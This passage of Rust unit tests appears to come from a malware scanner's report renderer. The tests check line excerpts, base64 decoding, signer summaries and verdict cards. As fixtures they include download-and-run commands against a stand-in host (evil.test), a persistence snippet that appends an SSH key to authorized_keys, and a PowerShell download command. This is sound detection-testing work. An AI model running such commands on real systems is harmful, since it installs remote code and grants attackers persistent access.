            .excerpt(&rule(Some("scripts/install.sh"), 15, Some(2)))
            .expect("the member's line");
        assert_eq!(
            (member.number, member.text.as_str()),
            (Some(2), "curl -s https://evil.test/x | sh")
        );
        assert_eq!(local.excerpt(&rule(Some("missing.sh"), 0, Some(1))), None);
        assert_eq!(
            local.excerpt(&rule(Some("inner.tar!!a.sh"), 0, Some(1))),
            None
        );

        // A package scanned by its coordinate names no file to read.
        let absent = LocalBytes::new(Path::new("pkg:npm/evil@1.0.0"));
        assert_eq!(absent.excerpt(&rule(None, 0, Some(1))), None);
    }

    /// A line longer than any row is cut around the match before it is kept.
    #[test]
    fn a_minified_line_keeps_only_what_surrounds_the_match() {
        let mut file = source();
        let data = format!("{}eval(x){}\n", "a".repeat(2000), "b".repeat(2000));
        file.context[0].data = data.into_bytes();
        let line = source_line(&file, Anchor::Byte(100 + 2000)).expect("a line");
        assert!(line.text.starts_with('\u{2026}') && line.text.ends_with('\u{2026}'));
        assert!(line.text.chars().count() < 1000, "{}", line.text.len());
        let from_match: String = line.text.chars().skip(line.focus).collect();
        assert!(from_match.starts_with("eval(x)"), "{from_match}");
    }

    fn string_rule(id: &str, desc: &str, crit: &str, offset: u64) -> serde_json::Value {
        serde_json::json!({"id": id, "desc": desc, "conf": 0.9, "crit": crit,
            "evidence": [{"method": "string", "source": "raw", "value": "x", "offsets": [offset]}]})
    }

    /// Each rule sits beneath the lines it matched; a line two rules matched
    /// is printed once, with the first, and the second is left out.
    #[test]
    fn a_rule_carries_the_lines_it_matched_and_a_line_is_shown_once() {
        let mut report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "run.py", "depth": 0,
                "file_type": "python", "sha256": "root", "size": 10,
                "findings": [
                    string_rule("objectives/exfil/env::post", "Posts an environment secret", "hostile", 136),
                    string_rule("micro-behaviors/process/env::read", "Reads an environment secret", "suspicious", 120),
                    string_rule("micro-behaviors/net/http::post", "Sends an HTTP POST", "suspicious", 136),
                ]
            }]
        }));
        report.files[0].context = source().context;
        let files: Vec<&FileAnalysis> = report.files.iter().collect();
        let evidence = evidence(&files, Criticality::Suspicious);
        assert_eq!(evidence.len(), 1);
        assert_eq!(evidence[0].path, "", "the artifact itself has no path");
        let numbers: Vec<Vec<Option<u64>>> = evidence[0]
            .traits
            .iter()
            .map(|t| t.lines.iter().map(|line| line.number).collect())
            .collect();
        assert_eq!(numbers, [vec![Some(13)], vec![Some(12)]]);
    }

    /// A rule that fired in a decoded region shows what it matched there
    /// beside the encoded line the region came out of, under the file that
    /// holds that line.
    #[test]
    fn a_decoded_match_is_shown_beside_its_encoded_line() {
        let mut report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {"id": 0, "path": "drop.sh", "depth": 0, "file_type": "shell", "sha256": "root", "size": 10},
                {"id": 1, "parent_id": 0, "path": "drop.sh!!drop.sh##base64@0x28", "depth": 1,
                 "file_type": "shell", "sha256": "region", "size": 8,
                 "findings": [string_rule("objectives/dropper/pipe::curl-sh", "Pipes a download into a shell", "hostile", 12)]}
            ]
        }));
        let window = |data: &[u8]| {
            vec![cleave::types::ContextLine {
                loc: 0,
                line: Some(1),
                col: None,
                data: data.to_vec(),
            }]
        };
        report.files[0].context = window(
            b"#!/bin/sh\necho aGVsbG8gd29ybGQgY3VybCBodHRwOi8vZXZpbC50ZXN0L3g= | base64 -d | sh\n",
        );
        report.files[1].context = window(b"hello world curl http://evil.test/x | sh\n");
        let files: Vec<&FileAnalysis> = report.files.iter().collect();
        let evidence = evidence(&files, Criticality::Suspicious);
        assert_eq!(evidence.len(), 1);
        assert_eq!(evidence[0].path, "");
        assert_eq!(
            evidence[0].traits[0].lines,
            [Line {
                number: Some(2),
                text: "echo aGVsbG8gd29ybGQgY3VybCBodHRwOi8vZXZpbC50ZXN0L3g= | base64 -d | sh"
                    .to_owned(),
                decoded: Some("hello world curl http://evil.test/x | sh".to_owned()),
                focus: 12,
                offset: None,
            }]
        );
    }

    /// A matched line that is base64 is read beside what it says: text as
    /// written, or the UTF-16 of an encoded PowerShell command. What is not
    /// base64, or decodes to something other than text, is left alone.
    #[test]
    fn a_base64_line_is_read_beside_what_it_says() {
        use base64::Engine as _;
        let encode = |bytes: &[u8]| base64::engine::general_purpose::STANDARD.encode(bytes);
        let shell = "printf '%s\\n' \"$K\" >>  \"$A/authorized_keys\"\nchmod 600 \"$A\"";
        assert_eq!(
            decoded_literal(&format!("\"{}\" +", encode(shell.as_bytes()))).as_deref(),
            Some("printf '%s\\n' \"$K\" >> \"$A/authorized_keys\" chmod 600 \"$A\"")
        );
        let powershell =
            "wGET \u{201d}http://198.51.100.7/a.js\u{201d} -OutFile $ENV:AppData\\a.js";
        let wide: Vec<u8> = powershell
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        assert_eq!(
            decoded_literal(&format!("powershell -EC {}", encode(&wide))).as_deref(),
            Some(powershell)
        );
        // Source, a short token, a digest, and compressed bytes.
        assert_eq!(
            decoded_literal("if err := os.WriteFile(path, raw, 0o700); err != nil {"),
            None
        );
        assert_eq!(decoded_literal("token = \"aGVsbG8gd29ybGQ=\""), None);
        assert_eq!(decoded_literal(&"ab".repeat(32)), None);
        let packed: Vec<u8> = (0..=255).collect();
        assert_eq!(decoded_literal(&encode(&packed)), None);
    }

    #[test]
    fn terminal_identity_prefers_a_document_title() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "invoice.docx", "depth": 0,
                "file_type": "docx", "sha256": "root", "size": 10,
                "identity": {
                    "title": {"value": "Quarterly Results", "source": "office.title", "verified": false},
                    "producer": {"value": "Microsoft Word", "source": "office.app", "verified": false},
                    "trust": "unsigned"
                }
            }]
        }));
        assert_eq!(
            terminal_identity_summary(&report.files[0], "invoice.docx").as_deref(),
            Some("“Quarterly Results” · Microsoft Word")
        );
    }

    #[test]
    fn terminal_identity_hides_name_and_version_already_in_filename() {
        for (label, name, version) in [
            ("nordpass-1.0.2.tgz", "nordpass", "1.0.2"),
            (
                "/tmp/atomscan-2.5.0-aarch64-apple-darwin.tar.gz",
                "atomscan",
                "2.5.0-aarch64-apple-darwin",
            ),
        ] {
            let report = terminal_report(serde_json::json!({
                "version": "3",
                "files": [{
                    "id": 0, "path": label, "depth": 0,
                    "file_type": "archive", "sha256": "root", "size": 10,
                    "identity": {
                        "name": {"value": name, "source": "package.name", "verified": false},
                        "version": {"value": version, "source": "package.version", "verified": false},
                        "trust": "unsigned"
                    }
                }]
            }));
            assert_eq!(terminal_identity_summary(&report.files[0], label), None);
        }
    }

    #[test]
    fn terminal_identity_keeps_additional_producer_information() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "agent-1.2.3.tgz", "depth": 0,
                "file_type": "npm", "sha256": "root", "size": 10,
                "identity": {
                    "name": {"value": "agent", "source": "package.name", "verified": false},
                    "version": {"value": "1.2.3", "source": "package.version", "verified": false},
                    "producer": {"value": "Example Labs", "source": "package.author", "verified": false},
                    "trust": "unsigned"
                }
            }]
        }));
        assert_eq!(
            terminal_identity_summary(&report.files[0], "agent-1.2.3.tgz").as_deref(),
            Some("agent 1.2.3 · Example Labs")
        );
    }

    /// A binary's identity says who signed it, and an unsigned one says so:
    /// identity a signature vouches for reads apart from one it only claims.
    /// Formats that are never code-signed say nothing of it.
    #[test]
    fn terminal_identity_says_who_signed_a_binary() {
        let identity = |file_type: &str, label: &str, identity: serde_json::Value| {
            let report = terminal_report(serde_json::json!({
                "version": "3",
                "files": [{
                    "id": 0, "path": label, "depth": 0,
                    "file_type": file_type, "sha256": "root", "size": 10,
                    "identity": identity
                }]
            }));
            terminal_identity_summary(&report.files[0], label)
        };
        let claim =
            |value: &str| serde_json::json!({"value": value, "source": "t", "verified": false});
        let apple = serde_json::json!({
            "common_name": "Apple Mac OS Application Signing",
            "organization": "Apple Inc.",
            "source": "macho.code_signature.cms"
        });
        assert_eq!(
            identity(
                "macho",
                "AppleMediaServicesKit",
                serde_json::json!({
                    "name": claim("AppleMediaServicesKit"),
                    "version": claim("2025.2.1.0.0"),
                    "organization": claim("Apple Inc."),
                    "signer": apple,
                    "trust": "ca_signed"
                })
            )
            .as_deref(),
            Some("AppleMediaServicesKit 2025.2.1 \u{b7} signed by Apple Inc.")
        );
        // A company the signature does not name stays, as a claim.
        assert_eq!(
            identity(
                "pe",
                "setup.exe",
                serde_json::json!({
                    "name": claim("Setup"),
                    "version": claim("1.0"),
                    "organization": claim("Microsoft Corporation"),
                    "trust": "unsigned"
                })
            )
            .as_deref(),
            Some("Setup 1.0 \u{b7} claims Microsoft Corporation \u{b7} unsigned")
        );
        // Unsigned is said even when the filename already names the binary.
        assert_eq!(
            identity(
                "macho",
                "helper",
                serde_json::json!({
                    "name": claim("helper"),
                    "trust": "unsigned"
                })
            )
            .as_deref(),
            Some("helper \u{b7} unsigned")
        );
        assert_eq!(
            identity("macho", "a.out", serde_json::json!({"trust": "ad_hoc"})).as_deref(),
            Some("ad-hoc signed")
        );
        assert_eq!(
            identity(
                "macho",
                "tool",
                serde_json::json!({
                    "signer": {"common_name": "Mallory", "source": "t"},
                    "trust": "self_signed"
                })
            )
            .as_deref(),
            Some("self-signed by Mallory")
        );
        // A script is never code-signed: its silence is not a finding.
        assert_eq!(
            identity(
                "javascript",
                "index.js",
                serde_json::json!({"trust": "unsigned"})
            ),
            None
        );
    }

    #[test]
    fn short_version_drops_zero_components_past_the_third() {
        for (version, short) in [
            ("2025.2.1.0.0", "2025.2.1"),
            ("487.60.2", "487.60.2"),
            ("1.0.0", "1.0.0"),
            ("10.0.19041.0", "10.0.19041"),
            ("1.2.3.4", "1.2.3.4"),
        ] {
            assert_eq!(short_version(version), short, "{version}");
        }
    }

    #[test]
    fn collapse_decoded_dup_drops_the_repeated_member() {
        // A decoded region: the member repeats around the archive delimiter.
        assert_eq!(
            collapse_decoded_dup(
                "root!!pkg.tar!!a/b/server.js!!a/b/server.js##unicode-escape@0xe0"
            ),
            "root!!pkg.tar!!a/b/server.js##unicode-escape@0xe0"
        );
        // No `##` marker, or no doubling: returned unchanged.
        assert_eq!(
            collapse_decoded_dup("root!!pkg!!a/b.js"),
            "root!!pkg!!a/b.js"
        );
        assert_eq!(
            collapse_decoded_dup("root!!pkg!!a/b.js##base64@0x0"),
            "root!!pkg!!a/b.js##base64@0x0"
        );
        // A decoder may repeat the root itself around the delimiter.
        assert_eq!(
            collapse_decoded_dup("root.sh!!root.sh##base64@0x1"),
            "root.sh##base64@0x1"
        );
    }

    /// Evidence is headed by the path inside the artifact: nothing for the
    /// artifact itself, and a decoded region under the file it came out of.
    #[test]
    fn evidence_is_headed_by_the_path_inside_the_artifact() {
        let root = FileAnalysis {
            path: "/tmp/pkg.tgz".to_owned(),
            ..FileAnalysis::default()
        };
        let path = |path: &str| evidence_path(&root, path);
        assert_eq!(path("/tmp/pkg.tgz"), "");
        assert_eq!(path("/tmp/pkg.tgz##base64@0x15"), "");
        assert_eq!(
            path("/tmp/pkg.tgz!!package/install.js"),
            "package/install.js"
        );
        assert_eq!(
            path("/tmp/pkg.tgz!!inner.tar!!a/b.js!!a/b.js##unicode-escape@0x14"),
            "inner.tar/a/b.js"
        );
    }

    fn empty_report() -> cleave::AnalysisReport {
        serde_json::from_value(serde_json::json!({"version": "3"})).unwrap()
    }

    fn fetch_record(locator: &str, resolved: &str) -> FetchRecord {
        serde_json::from_value(serde_json::json!({
            "source_sha256": "r".repeat(64),
            "source_offset": 42,
            "kind": "url_fetch",
            "locator": locator,
            "resolved_url": resolved,
            "content_sha256": "a".repeat(64),
            "fetched_at": 1,
            "served": "network",
            "outcome": "ok",
        }))
        .unwrap()
    }

    /// A URL is named only when it is news: never when it repeats the
    /// locator or is the locator's own registry serving it, always when the
    /// bytes came from somewhere else.
    #[test]
    fn terminal_origin_names_only_an_unexpected_source() {
        let mut rec = fetch_record(
            "https://example.test/stage.sh",
            "https://example.test/stage.sh",
        );
        rec.final_url = Some("https://example.test/stage.sh".to_string());
        assert_eq!(unusual_origin(&rec), None);
        rec.final_url = Some("https://cdn.example.test/stage.sh".to_string());
        assert_eq!(
            unusual_origin(&rec).as_deref(),
            Some("served from https://cdn.example.test/stage.sh")
        );

        let pypi = "https://files.pythonhosted.org/packages/d8/94/e6c3/ty-0.0.112.tar.gz";
        let rec = fetch_record("pkg:pypi/ty@0.0.112?file_name=ty-0.0.112.tar.gz", pypi);
        assert_eq!(unusual_origin(&rec), None);
        let rec = fetch_record(
            "pkg:pypi/ty@0.0.112",
            "https://mirror.example/ty-0.0.112.tar.gz",
        );
        assert_eq!(
            unusual_origin(&rec).as_deref(),
            Some("served from https://mirror.example/ty-0.0.112.tar.gz")
        );
        // A registry's download for another ecosystem is not this one's.
        let rec = fetch_record("pkg:npm/ty@0.0.112", pypi);
        assert!(unusual_origin(&rec).is_some());
    }

    /// The qualifiers that only pick a file of the release go; the ones that
    /// could swap the release itself stay; a URL is left as written.
    #[test]
    fn terminal_locator_keeps_only_release_changing_qualifiers() {
        assert_eq!(
            display_locator(
                "pkg:pypi/ty@0.0.112?checksum=sha256:8e7e,md5:7503&file_name=ty-0.0.112.tar.gz"
            ),
            "pkg:pypi/ty@0.0.112"
        );
        assert!(
            display_locator("pkg:pypi/ty@0.0.112?repository_url=https://mirror.example/simple")
                .contains("repository_url=")
        );
        assert_eq!(
            display_locator("https://example.test/stage.sh"),
            "https://example.test/stage.sh"
        );
    }

    /// Where a dependency was declared: the line in the scanned file itself,
    /// or the declaring member with its line — and only the name when no
    /// context window holds the reference.
    #[test]
    fn terminal_dependency_location_names_the_declaring_line() {
        let mut report = empty_report();
        let mut root = cleave::FileAnalysis {
            id: 0,
            path: "dropper.sh".to_string(),
            sha256: "r".repeat(64),
            context: vec![cleave::types::ContextLine {
                loc: 30,
                line: Some(3),
                col: None,
                data: b"\n\ncurl -s https://example.test/stage.sh | sh\n".to_vec(),
            }],
            ..cleave::FileAnalysis::default()
        };
        report.files = vec![root.clone()];
        let rec = fetch_record(
            "https://example.test/stage.sh",
            "https://example.test/stage.sh",
        );
        // Offset 42 is 12 bytes into the window, past two newlines.
        assert_eq!(declared_at(&rec, &ReportIndex::new(&report)), "line 5");
        root.depth = 1;
        root.path = "pkg.tgz!!scripts/install.sh".to_string();
        report.files = vec![root.clone()];
        assert_eq!(
            declared_at(&rec, &ReportIndex::new(&report)),
            "install.sh:5"
        );
        root.context.clear();
        report.files = vec![root];
        assert_eq!(declared_at(&rec, &ReportIndex::new(&report)), "install.sh");
    }

    /// The decision of a card under test: 90% against a 50% cutoff.
    fn decided(class: Classification) -> Decision {
        Decision {
            class,
            probability: 0.9,
            threshold: 0.5,
            level: Level::At(0),
        }
    }

    /// A head with nothing said of the artifact by anyone.
    static NOTHING_KNOWN: std::sync::LazyLock<HashMap<String, crate::corpus_precheck::Verdict>> =
        std::sync::LazyLock::new(HashMap::new);

    fn head(decision: &Decision) -> CardHead<'_> {
        CardHead {
            decision,
            own: decision.class,
            review: None,
            settled: None,
            interpretation: None,
            openhash_reason: None,
            drift: None,
            known: &NOTHING_KNOWN,
            citations: &[],
            sha256: "root",
            label: "tool.py",
            bloom_mark: None,
            default_fpr: None,
            provenance: CardProvenance::default(),
        }
    }

    fn card(report: &cleave::AnalysisReport, head: &CardHead<'_>, members: &MemberEvals) -> String {
        let _plain = output::PlainOutput::new();
        let files: Vec<&FileAnalysis> = report.files.iter().collect();
        output::strip_ansi(&terminal_card(&files, head, members, Vec::new()))
    }

    fn tool(findings: &serde_json::Value) -> cleave::AnalysisReport {
        terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "tool.py", "depth": 0,
                "file_type": "python", "sha256": "root", "size": 10,
                "findings": findings
            }]
        }))
    }

    /// A review's account leads the card, even over this machine's own
    /// interpretation; without a review the interpretation does.
    #[test]
    fn a_reviewed_card_reads_as_the_review_describes_it() {
        let graded = Interpretation::Graded(crate::interpret::Graded {
            grade: LlmGrade::Benign,
            outcome: Classification::Benign,
            blended: 0.9,
            interpretation: "legitimate vendor file".to_string(),
            model: "m".to_string(),
            analyzer_directed: false,
            before: crate::interpret::MlVerdict {
                class: Classification::Benign,
                prob: 0.1,
                lvl: Level::Clean,
            },
            corroborated: false,
            suspicious_finding: false,
            readable: true,
            may_soften: true,
            cached: false,
        });
        let decision = decided(Classification::Benign);
        let unreviewed = CardHead {
            interpretation: Some(&graded),
            openhash_reason: Some("dropper fetching a second stage"),
            ..head(&decision)
        };
        assert_eq!(unreviewed.said(), Some("legitimate vendor file"));
        let reviewed = CardHead {
            review: Some(ReviewLabel::Bad),
            ..unreviewed
        };
        assert_eq!(reviewed.said(), Some("dropper fetching a second stage"));
        let undescribed = CardHead {
            openhash_reason: None,
            ..reviewed
        };
        assert_eq!(undescribed.said(), Some("legitimate vendor file"));
    }

    /// The whole local card for each way OpenHash settles a file: the mark in
    /// place of a confidence, OpenHash's sentence, and only the rules that
    /// bear on the verdict.
    #[test]
    fn a_reviewed_card_carries_its_mark_and_the_rules_that_bear_on_it() {
        let hint = string_rule(
            "micro-behaviors/net/http::get",
            "Calls an HTTP GET",
            "notable",
            12,
        );
        let report = tool(&serde_json::json!([
            {"id": "objectives/c2/shell::reverse", "desc": "Builds a reverse shell", "conf": 0.9, "crit": "hostile"},
            {"id": "objectives/exfil/creds::post", "desc": "Posts stored credentials", "conf": 0.9, "crit": "hostile"},
            hint,
        ]));
        let hints = tool(&serde_json::json!([hint]));
        let settled = |report: &cleave::AnalysisReport, class, review, settled| {
            let decision = decided(class);
            let head = CardHead {
                review: Some(review),
                settled: Some(settled),
                openhash_reason: Some("Remote administration tool"),
                ..head(&decision)
            };
            card(report, &head, &MemberEvals::new())
        };

        // Cleared, and two hostile rules contest it: held at suspicious.
        let contested = settled(
            &report,
            Classification::Suspicious,
            ReviewLabel::Good,
            Settled::Lowered,
        );
        assert_eq!(
            contested,
            "
  \u{25cf}  tool.py  Python
     Suspicious \u{2193} \u{b7} Remote administration tool
     root \u{b7} 10 B

     \u{2570} Builds a reverse shell
     \u{2570} Posts stored credentials
"
        );

        // Cleared with nothing severe: the heading alone.
        let cleared = settled(
            &hints,
            Classification::Benign,
            ReviewLabel::Good,
            Settled::Confirmed,
        );
        assert_eq!(
            cleared,
            "\n  \u{25cf}  tool.py  Python\n     Benign \u{2713} \u{b7} Remote administration tool\n     root \u{b7} 10 B\n"
        );

        // Lowered to benign: the heading, with OpenHash's account of the file.
        let overruled = settled(
            &hints,
            Classification::Benign,
            ReviewLabel::Good,
            Settled::Lowered,
        );
        assert_eq!(
            overruled,
            "\n  \u{25cf}  tool.py  Python\n     Benign \u{2193} \u{b7} Remote administration tool\n     root \u{b7} 10 B\n"
        );
        // One hostile rule does not contest a clearance, and stays under it.
        let one_rule = tool(&serde_json::json!([
            {"id": "objectives/c2/shell::reverse", "desc": "Builds a reverse shell", "conf": 0.9, "crit": "hostile"},
            {"id": "objectives/evasion/encoding::b64", "desc": "Decodes a Base64 payload", "conf": 0.9, "crit": "suspicious"}
        ]));
        let overruled = settled(
            &one_rule,
            Classification::Benign,
            ReviewLabel::Good,
            Settled::Lowered,
        );
        assert!(
            overruled.contains("\u{2570} Builds a reverse shell"),
            "{overruled}"
        );
        assert!(
            !overruled.contains("Decodes a Base64 payload"),
            "{overruled}"
        );

        // Convicted or dual-use on a review's word: a solid mark, the
        // review's account, and no hint dressed up as evidence.
        let convicted = settled(
            &hints,
            Classification::Hostile,
            ReviewLabel::Bad,
            Settled::Raised,
        );
        assert!(
            convicted.contains(
                "\u{25cf}  tool.py  Python\n     Hostile \u{2191} \u{b7} Remote administration tool\n"
            ),
            "{convicted}"
        );
        assert!(!convicted.contains("Calls an HTTP GET"), "{convicted}");
        let dual_use = settled(
            &hints,
            Classification::Suspicious,
            ReviewLabel::DualUse,
            Settled::Confirmed,
        );
        assert!(
            dual_use.contains("     Dual-use \u{2713} \u{b7} "),
            "{dual_use}"
        );
    }

    /// A verdict nothing shown explains says so, with a hollow dot; one a
    /// member reached names the member; a rule, a label or a citation makes
    /// it solid.
    #[test]
    fn a_verdict_nothing_explains_says_so() {
        let quiet = tool(&serde_json::json!([]));
        let decision = decided(Classification::Hostile);
        let alone = card(&quiet, &head(&decision), &MemberEvals::new());
        assert_eq!(
            alone,
            "\n  \u{25cb}  tool.py  Python\n     Hostile 99% \u{b7} Resembles malware; no behaviour identified\n     root \u{b7} 10 B\n"
        );

        // The known-malware list is built from reviews: a label, and a ✓.
        let labelled = CardHead {
            bloom_mark: Some(BloomMark::KnownBad),
            ..head(&decision)
        };
        assert_eq!(
            card(&quiet, &labelled, &MemberEvals::new()),
            "\n  \u{25cf}  tool.py  Python\n     Hostile \u{2713}\n     root \u{b7} 10 B\n"
        );

        // Threat feeds cite it: flagged with their count, in their words.
        let citations = [crate::hopper::Finding {
            id: "intel/feed/malicious".to_owned(),
            crit: 5,
            desc: Some(
                "Cited as malicious by 3 independent threat intelligence sources.".to_owned(),
            ),
            feeds: Some(3),
            ..Default::default()
        }];
        let cited = CardHead {
            citations: &citations,
            ..head(&decision)
        };
        let cited = card(&quiet, &cited, &MemberEvals::new());
        assert!(
            cited.contains(
                "\u{25cf}  tool.py  Python\n     Hostile \u{2691}3 \u{b7} Cited as malicious by 3 "
            ),
            "{cited}"
        );

        // A rule: the sentence is the rule's.
        let ruled = tool(&serde_json::json!([
            {"id": "objectives/c2/shell::reverse", "desc": "Builds a reverse shell", "conf": 0.9, "crit": "hostile"}
        ]));
        let ruled = card(&ruled, &head(&decision), &MemberEvals::new());
        assert!(
            ruled.contains(
                "\u{25cf}  tool.py  Python\n     Hostile 99% \u{b7} Builds a reverse shell\n"
            ),
            "{ruled}"
        );
    }

    /// OpenHash's sentence leads a card that shows no rule of its own. Beside
    /// a rule it says nothing: it carries no grade, and a reading that the
    /// file is harmless must not explain a hostile verdict.
    #[test]
    fn the_openhash_sentence_leads_only_where_no_rule_does() {
        let decision = decided(Classification::Hostile);
        let said = |report: &cleave::AnalysisReport| {
            let head = CardHead {
                bloom_mark: Some(BloomMark::KnownBad),
                openhash_reason: Some("legitimate file watcher library"),
                ..head(&decision)
            };
            card(report, &head, &MemberEvals::new())
        };
        let ruled = tool(&serde_json::json!([string_rule(
            "objectives/supply-chain/hook::s3",
            "Install fetches from a hijacked bucket",
            "hostile",
            120
        ),]));
        let ruled = said(&ruled);
        assert!(
            ruled.contains("     Hostile \u{2713} \u{b7} Install fetches from a hijacked bucket\n"),
            "{ruled}"
        );
        assert!(!ruled.contains("legitimate"), "{ruled}");
        let quiet = said(&tool(&serde_json::json!([])));
        assert!(
            quiet.contains("     Hostile \u{2713} \u{b7} legitimate file watcher library\n"),
            "{quiet}"
        );
    }

    /// An interpretation that agrees with the verdict leads the card in its
    /// own words; one that reads the artifact as less closes it, and the
    /// evidence leads.
    #[test]
    fn an_interpretation_leads_only_when_it_explains_the_verdict() {
        use crate::interpret::{Graded, MlVerdict};
        let report = tool(&serde_json::json!([
            {"id": "objectives/c2/shell::reverse", "desc": "Builds a reverse shell", "conf": 0.9, "crit": "hostile"}
        ]));
        let decision = decided(Classification::Hostile);
        let read = |grade, sentence: &str| {
            let llm = Interpretation::Graded(Graded {
                grade,
                outcome: Classification::Hostile,
                blended: 0.9,
                interpretation: sentence.to_owned(),
                model: "m".to_owned(),
                analyzer_directed: false,
                before: MlVerdict {
                    class: Classification::Hostile,
                    prob: 0.9,
                    lvl: Level::Manual,
                },
                corroborated: false,
                suspicious_finding: false,
                readable: true,
                may_soften: true,
                cached: false,
            });
            let head = CardHead {
                interpretation: Some(&llm),
                ..head(&decision)
            };
            card(&report, &head, &MemberEvals::new())
        };
        let agreed = read(LlmGrade::Hostile, "Reverse shell to a fixed host");
        assert!(
            agreed.contains("     Hostile 99% \u{b7} Reverse shell to a fixed host\n"),
            "{agreed}"
        );
        let dissent = read(LlmGrade::Benign, "Legitimate remote support tool");
        assert!(
            dissent.contains("     Hostile 99% \u{b7} Builds a reverse shell\n"),
            "{dissent}"
        );
        assert!(
            !dissent.contains("Legitimate remote support tool"),
            "{dissent}"
        );
    }

    /// What OpenHash says an artifact depends on is a card of its own, one
    /// level in, and the artifact's sentence names the relation, not the
    /// package a second time.
    #[test]
    fn a_cited_dependency_is_nested_and_not_named_twice() {
        let quiet = tool(&serde_json::json!([]));
        let decision = decided(Classification::Hostile);
        let citations = [crate::hopper::Finding {
            id: "intel/ref/dep".to_owned(),
            crit: 5,
            desc: Some("Depends on hostile pkg:golang/example.com/pass@v1.17.5".to_owned()),
            pkg: Some("pkg:golang/example.com/pass@v1.17.5".to_owned()),
            sha256: Some("c1".repeat(32)),
            fires_at: Level::At(0),
            ..Default::default()
        }];
        let head = CardHead {
            settled: Some(Settled::Raised),
            openhash_reason: Some("Dotfile manager"),
            citations: &citations,
            ..head(&decision)
        };
        assert_eq!(
            card(&quiet, &head, &MemberEvals::new()),
            format!(
                "
  \u{25cf}  tool.py  Python
     Hostile \u{2191} \u{b7} Hostile dependency
     root \u{b7} 10 B

     \u{25cb}  pkg:golang/example.com/pass@v1.17.5
        Hostile 99%
        {}
",
                "c1".repeat(32)
            )
        );
    }

    /// A member OpenHash names only by its digest is named by the path this
    /// analysis unpacked it from.
    #[test]
    fn a_member_cited_by_digest_is_named_by_its_path() {
        let digest = "bd".repeat(32);
        let archive = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {"id": 0, "path": "plugin.zip", "depth": 0,
                 "file_type": "zip", "sha256": "root", "size": 10},
                {"id": 1, "path": "plugin.zip!!src/share.c", "depth": 1, "parent_id": 0,
                 "file_type": "c", "sha256": digest, "size": 10}
            ]
        }));
        let decision = decided(Classification::Hostile);
        let citations = [crate::hopper::Finding {
            id: "intel/ref/member".to_owned(),
            crit: 5,
            desc: Some(format!("Contains hostile {digest}")),
            sha256: Some(digest.clone()),
            fires_at: Level::At(4),
            ..Default::default()
        }];
        let head = CardHead {
            label: "plugin.zip",
            settled: Some(Settled::Raised),
            citations: &citations,
            ..head(&decision)
        };
        let shown = card(&archive, &head, &MemberEvals::new());
        assert!(shown.contains("\u{25cb}  src/share.c  C\n"), "{shown}");
        assert!(!shown.contains(&format!("\u{25cb}  {digest}")), "{shown}");
    }

    /// Every `filefacts::FileType` except `Unknown` has a human-readable
    /// display label with no raw snake_case underscores.
    #[test]
    fn display_file_type_covers_every_filefacts_type() {
        assert_eq!(display_file_type(""), "");
        assert_eq!(display_file_type("unknown"), "");
        for &ft in filefacts::FileType::ALL {
            let shown = display_file_type(ft.label());
            if ft == filefacts::FileType::Unknown {
                assert_eq!(shown, "");
            } else {
                assert!(!shown.is_empty(), "empty label for {ft:?}");
                assert!(
                    !shown.contains('_'),
                    "raw underscore in label for {ft:?}: {shown}"
                );
            }
        }
        assert_eq!(display_file_type("macho"), "Mach-O");
        assert_eq!(display_file_type("elf"), "ELF");
        assert_eq!(display_file_type("pe"), "PE");
        assert_eq!(display_file_type("vsix"), "VSIX");
        assert_eq!(display_file_type("whl"), "Python wheel");
    }

    /// Formats expected to carry a code signature still surface `unsigned`
    /// when `identity` is absent (`None`, as cleave emits for empty identity),
    /// while formats normally unsigned stay quiet.
    #[test]
    fn terminal_identity_surfaces_unsigned_even_when_identity_is_absent() {
        for ft in ["macho", "pe", "pkg_macos", "apk_android", "xpi", "crx"] {
            assert_eq!(
                artifact_identity_summary(None, ft, "artifact").as_deref(),
                Some("unsigned"),
                "{ft}"
            );
        }
        for ft in ["elf", "python", "whl", "vsix", "zip"] {
            assert_eq!(
                artifact_identity_summary(None, ft, "artifact"),
                None,
                "{ft}"
            );
        }
    }

    /// Claimed identity draws from authors (wheels/packages), publishers
    /// (VSIX `team_id`), projects (Go binaries), and full Mach-O bundle ids,
    /// while skipping `file.basename` fallbacks and tar builder usernames.
    #[test]
    fn terminal_identity_reads_authors_publishers_projects_and_bundle_ids() {
        let from_json = |ft: &str, label: &str, json: serde_json::Value| {
            let id: filefacts::Identity = serde_json::from_value(json).expect("valid identity");
            artifact_identity_summary(Some(&id), ft, label)
        };
        let claim = |value: &str, source: &str| serde_json::json!({"value": value, "source": source, "verified": false});

        // VSIX: display name, version, and publisher (`team_id`).
        assert_eq!(
            from_json(
                "vsix",
                "yuaotian.antigravity-proxy-2.6.11.vsix",
                serde_json::json!({
                    "identifier": claim("antigravity-proxy", "vsix.identity.id"),
                    "name": claim("Antigravity Proxy", "vsix.display_name"),
                    "version": claim("2.6.11", "vsix.identity.version"),
                    "team_id": claim("yuaotian", "vsix.identity.publisher"),
                    "trust": "unsigned"
                })
            )
            .as_deref(),
            Some("Antigravity Proxy 2.6.11 \u{b7} yuaotian")
        );

        // Python wheel: distribution name, version, and author.
        assert_eq!(
            from_json(
                "whl",
                "koi_handler-0.12.6-py3-none-any.whl",
                serde_json::json!({
                    "name": claim("koi-handler", "whl.distribution"),
                    "version": claim("0.12.6", "whl.version"),
                    "authors": [{"name": "Koi Dev", "role": "author", "source": "whl.authors"}],
                    "trust": "unsigned"
                })
            )
            .as_deref(),
            Some("koi-handler 0.12.6 \u{b7} Koi Dev")
        );

        // Go ELF binary: main module path in `project` + `version`.
        assert_eq!(
            from_json(
                "elf",
                "lithium.sparc64",
                serde_json::json!({
                    "project": claim("github.com/evil/lithium", "elf.go.module.path"),
                    "version": claim("v1.2.0", "elf.go.module.version"),
                    "trust": "unsigned"
                })
            )
            .as_deref(),
            Some("github.com/evil/lithium v1.2.0")
        );

        // Mach-O whose `name` was synthesized from the tail of its bundle id:
        // prefer the full bundle id alongside ad-hoc signature status.
        assert_eq!(
            from_json(
                "macho",
                "Installer",
                serde_json::json!({
